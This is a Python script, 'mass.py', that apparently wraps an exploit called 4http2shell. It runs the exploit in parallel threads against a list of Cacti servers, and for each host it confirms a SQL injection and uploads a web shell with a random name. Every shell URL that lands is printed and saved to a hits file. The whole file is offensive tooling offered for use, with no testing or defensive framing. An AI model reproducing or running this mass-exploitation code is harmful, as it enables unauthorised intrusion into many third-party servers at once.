#!/usr/bin/env python3
"""
4http2shell / mass - run the exploit down a list of targets.

    python mass.py -L targets.txt
    python mass.py -L targets.txt -T 16 -o hits.txt

Every target gets one verdict line, colour coded and unambiguous:

    VULN         shell dropped, url printed and saved with -o
    SQLI         injection confirmed, drop did not land (webroot / poller)
    NO-PREVIEW   guest session works, preview is denied to the guest
    GUEST-OFF    auth_profile does not hand out a session
    NOT-CACTI    no cacti surface answered
    UNREACHABLE  connect or TLS failed
    ERROR        anything else, reason printed
"""

from __future__ import annotations

import argparse
import importlib.util
import io
import sys
import threading
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

from rich.console import Console
from rich.table import Table

HERE = Path(__file__).resolve().parent
spec = importlib.util.spec_from_file_location("h2s", HERE / "4http2shell.py")
h2s = importlib.util.module_from_spec(spec)
spec.loader.exec_module(h2s)

console = Console(theme=h2s.THEME, highlight=False)
quiet = Console(file=io.StringIO(), theme=h2s.THEME, highlight=False)
lock = threading.Lock()

VERDICT = {
    "VULN": ("SHELL", h2s.OK),
    "SQLI": ("sqli", h2s.WARN),
    "NO-PREVIEW": ("no prv", h2s.WARN),
    "GUEST-OFF": ("guest off", h2s.DIM),
    "NOT-CACTI": ("not cacti", h2s.DIM),
    "UNREACHABLE": ("down", h2s.DIM),
    "ERROR": ("error", h2s.BAD),
}

EXIT_MAP = {
    2: "GUEST-OFF",
    3: "NO-PREVIEW",
    4: "SQLI",
    5: "SQLI",
    6: "SQLI",
    7: "UNREACHABLE",
}


def normalise(line: str, suffix: str = "") -> str | None:
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if "://" not in line:
        line = "http://" + line
    line = line.rstrip("/")
    if suffix:
        line += "/" + suffix.strip("/")
    return line


def scan(url: str, a: argparse.Namespace) -> dict:
    res = {"url": url, "verdict": "ERROR", "shell": "", "note": "", "ms": 0}
    ns = argparse.Namespace(
        base=url,
        webroot=a.webroot,
        os=a.os,
        cmd=None,
        graph_id=0,
        local_data_id=0,
        sleep=a.sleep,
        php_bin=None,
        rt_cache=None,
        shell_name=f"{a.prefix}{''.join(__import__('random').choices('abcdefghijklmnopqrstuvwxyz0123456789', k=5))}",
        stage_a=False,
        keep_setting=False,
        interactive=False,
        json=False,
    )

    try:
        t = h2s.Target(url, a.os)
        t.timeout = (a.timeout, 90)
        if t.get_soft("/") is None:
            res["verdict"], res["note"] = "UNREACHABLE", "no answer"
            return res
        ex = h2s.Exploit(t, ns)
        try:
            ex.preflight()
            if not ex.graph_id:
                res["verdict"], res["note"] = "NO-PREVIEW", "no graph listed"
                return res
            ex.prove_sqli()
            ex.prepare()
            shell = ex.upload()
            if shell:
                res["verdict"], res["shell"] = "VULN", shell
            else:
                res["verdict"], res["note"] = "SQLI", "drop did not land"
        except SystemExit as exc:
            res["verdict"] = EXIT_MAP.get(int(exc.code or 0), "ERROR")
        except Exception as exc:  # noqa: BLE001
            res["verdict"], res["note"] = "ERROR", type(exc).__name__
    finally:
        pass
    return res


def emit(res: dict) -> None:
    tag, colour = VERDICT[res["verdict"]]
    with lock:
        if res["verdict"] == "VULN":
            console.print(f"[{colour}]{tag:>9}[/]  {res['url']}")
            console.print(f"           [ok]->[/] [mono]{res['shell']}[/]")
        else:
            console.print(
                f"[{colour}]{tag:>9}[/]  {res['url']}" + (f"  [dim]{res['note']}[/]" if res["note"] else "")
            )


def main(argv=None) -> int:
    p = argparse.ArgumentParser(prog="mass", description="4http2shell over a list of targets")
    p.add_argument("-L", "--list", required=True, help="file with one url per line")
    p.add_argument("-T", "--threads", type=int, default=8, help="parallel targets (default 8)")
    p.add_argument("-W", "--webroot", help="webroot to try on every target")
    p.add_argument("--os", choices=("unix", "win"), default="unix")
    p.add_argument("-s", "--sleep", type=int, default=3, help="injection proof window")
    p.add_argument("-p", "--prefix", default="4h2s_", help="shell name prefix")
    p.add_argument("-S", "--suffix", default="", help="path appended to every host, e.g. /cacti")
    p.add_argument("--timeout", type=int, default=8, help="connect timeout per target")
    p.add_argument("-o", "--out", help="file to append hits to")
    p.add_argument("--only-vuln", action="store_true", help="print hits only")
    a = p.parse_args(argv)

    if a.list == "-":
        text = sys.stdin.read()
    else:
        src = Path(a.list)
        if not src.exists():
            console.print(f"[bad]list not found:[/] [mono]{src.resolve()}[/]")
            near = [f.name for f in src.parent.glob("*.txt") if f.is_file()]
            console.print(f"[dim]cwd: {Path.cwd()}[/]")
            if near:
                console.print(f"[dim]text files here: {', '.join(sorted(near)[:8])}[/]")
            console.print("[dim]one url per line, '#' for comments, '-' reads stdin[/]")
            return 2
        try:
            text = src.read_text(encoding="utf-8", errors="replace")
        except OSError as exc:
            console.print(f"[bad]cannot read {src}:[/] {exc.strerror}")
            return 2

    urls = []
    for line in text.splitlines():
        n = normalise(line, a.suffix)
        if n and n not in urls:
            urls.append(n)
    if not urls:
        console.print("[bad]no urls in the list[/]")
        console.print("[dim]one url per line, '#' for comments, '-' reads stdin[/]")
        return 2

    console.print(f"[brand]4http2shell[/] mass · {len(urls)} targets · {a.threads} threads\n")
    h2s.console = quiet  # module chatter goes to a sink, one line per target stays

    hits: list[dict] = []
    counts: dict[str, int] = {}

    def work(u: str) -> None:
        r = scan(u, a)
        with lock:
            counts[r["verdict"]] = counts.get(r["verdict"], 0) + 1
            if r["verdict"] == "VULN":
                hits.append(r)
                if a.out:
                    Path(a.out).open("a", encoding="utf-8").write(r["shell"] + "\n")
        if not a.only_vuln or r["verdict"] == "VULN":
            emit(r)

    with ThreadPoolExecutor(max_workers=max(1, a.threads)) as pool:
        list(pool.map(work, urls))

    t = Table(box=h2s.SIMPLE_HEAVY, show_header=False, border_style="frame", padding=(0, 2))
    t.add_column(style="brand", justify="right")
    t.add_column(justify="left")
    for k in ("VULN", "SQLI", "NO-PREVIEW", "GUEST-OFF", "NOT-CACTI", "UNREACHABLE", "ERROR"):
        if counts.get(k):
            t.add_row(k, str(counts[k]))
    t.add_row("total", str(len(urls)))

    console.print()
    console.print(t)
    if hits:
        console.print(f"\n[ok]{len(hits)} shell(s)[/]" + (f" -> [mono]{a.out}[/]" if a.out else ""))
        for h in hits:
            console.print(f"  [mono]{h['shell']}[/]")
    return 0 if hits else 1


if __name__ == "__main__":
    raise SystemExit(main())
